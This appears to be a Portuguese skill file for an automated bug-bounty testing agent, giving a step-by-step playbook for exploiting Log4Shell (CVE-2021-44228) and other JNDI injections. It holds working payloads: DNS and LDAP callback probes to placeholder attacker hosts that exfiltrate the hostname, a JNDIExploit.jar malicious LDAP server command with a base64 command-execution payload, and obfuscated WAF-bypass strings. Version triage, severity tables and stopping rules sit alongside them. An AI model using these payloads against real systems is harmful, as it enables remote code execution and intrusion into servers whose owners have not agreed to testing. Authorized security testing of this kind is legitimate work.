---
title: RCE — JNDI e Log4Shell
tags: [rce, log4shell, log4j, jndi, ldap, rmi, jndi-injection, cve-2021-44228, java]
upstream: hexbrainai.com (HackerOne #1624137 DoD/Log4Shell, #703910 Mail.ru/JMX RMI, #983548 QIWI/MobileIron, #2182202 MTN/CVE-2023-36845)
---

# RCE — JNDI e Log4Shell

> Log4Shell (CVE-2021-44228) é uma injeção de **lookup JNDI** no log do Log4j:
> qualquer string logada pode conter `${jndi:ldap://...}` e o servidor busca e
> carrega código remoto. A prova é o **callback** ao seu servidor LDAP/HTTP.

## Quando usar

- Stack **Java** (Spring, Tomcat, Solr, Elasticsearch, apps corporativas).
- Headers/parâmetros/campos que vão para log: `User-Agent`, `X-Forwarded-For`,
  `Referer`, `username`, `q`, qualquer campo logado.
- Versão de Log4j 2.0–2.14.1 (Log4Shell), ou lookups JNDI habilitados.

## 1. Sonda mínima (só callback, sem executar código)

```
${jndi:ldap://SEU-LDAP/a}
${jndi:ldap://${hostName}.SEU-DNS/a}      # DNS exfil do hostname
${jndi:dns://SEU-DNS/a}
${${lower:j}ndi:${lower:l}dap://SEU-LDAP/a}   # bypass de filtro
```

Caso DoD #1624137:

```
https://ALVO/?x=${jndi:ldap://${hostName}.uri.xxxxx.burpcollaborator.net/a}
```

O Burp Collaborator recebeu o ping reverso → **vulnerável**. Aqui a prova é o
**callback**, não execução de comando.

## 2. De callback a RCE

O callback prova a vulnerabilidade; para RCE você precisa de um servidor
LDAP/HTTP malicioso que sirva a classe Java (gadget) com `javaCodebase`:

```bash
# ferramenta típica: JNDI-Exploit-Kit / marshalsec + classe compilada
java -jar JNDIExploit.jar -i SEU-IP -p 8888
# então
${jndi:ldap://SEU-IP:1389/Basic/Command/Base64/<base64 de id>}
```

A execução da classe é a prova de RCE; sem ela, você tem **JNDI injection**
(callback) → High, não Critical.

## 3. Bypass de WAF/filtro de string

```
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//...}
${jndi:${lower:l}${lower:d}a${lower:p}://...}
${${::-j}${::-n}${::-d}${::-i}:...}
```

Filtros simples (`jndi` literal) caem com `lower`/`env`/`::-`. Teste variações de
case e separadores.

## 4. JNDI em outros contextos (não Log4j)

- **JMX RMI** (Mail.ru #703910): `rmi://` controlado → desserialização → RCE.
- **MobileIron** (#983548): RCE não autenticado com bypass de WAF.
- **CVE-2023-36845** (MTN #2182202): injeção de variável PHP `PHPRC` no
  Juniper/Edge → RCE.
- Lookups JNDI em templates/config de app Java (não só log).

Sinal: campos que aceitam URL/protocolo em stack Java; `ldap://`, `rmi://`,
`dns://` controlados.

## 5. Versões e correção (triagem)

| Versão Log4j | Estado |
|---|---|
| 2.0–2.14.1 | vulnerável (Log4Shell) |
| 2.15.0 | corrige LDAP, mas bypass (DoS) |
| 2.16.0 | remove lookups de mensagem |
| 2.17.0+ | corrige CVE-2021-45105/44832 |
| 1.2.x | CVE-2021-4104 (JMSAppender) |

Confirme a versão pelo banner/erro antes de afirmar o CVE.

## 6. Confirmar o impacto real

| Prova | Severidade |
|---|---|
| Callback DNS/LDAP recebido | High (JNDI injection) |
| Classe carregada e `id` executado | Critical (RCE) |
| Só erro de parse do lookup | não provado |

## Evidência mínima (`record_finding`)

- `endpoint`/header/campo com o payload literal.
- `evidence`: linha do listener (LDAP/DNS/HTTP) com data/hora e caminho único; ou
  saída de `id` se a classe executou.
- `control_evidence`: mesmo campo sem o `${jndi:...}` (sem callback).
- `versao`: Log4j/componente e versão, se confirmada.

## Cobertura (`record_coverage`)

- `sonda` — qual `${jndi:...}` enviada e em qual campo?
- `callback` — LDAP/DNS/HTTP recebido?
- `bypass` — `lower`/`env`/`::-` necessários?
- `rce` — classe executou `id`?
- `versao` — vulnerável confirmada?

## Falsos positivos e kill signals

- Nenhum callback → não vulnerável (ou lookup desabilitado).
- Callback de **DNS** apenas pode ser resolver/prefetch; prefira LDAP/HTTP.
- Versão ≥ 2.16 com lookups removidos → sem Log4Shell.
- WAF devolve 403 na sonda literal, mas variações passam (teste bypass).
- Erro de log que **mostra** o `${jndi:...}` sem resolver → não executou.

## Orçamento e parada

- Comece pela sonda de callback (barata e segura); só monte o LDAP malicioso se
  houver callback.
- Um callback por campo/caminho único; não spame o listener.
- Se a versão é corrigida, registre e pare; não insista em payloads de RCE.
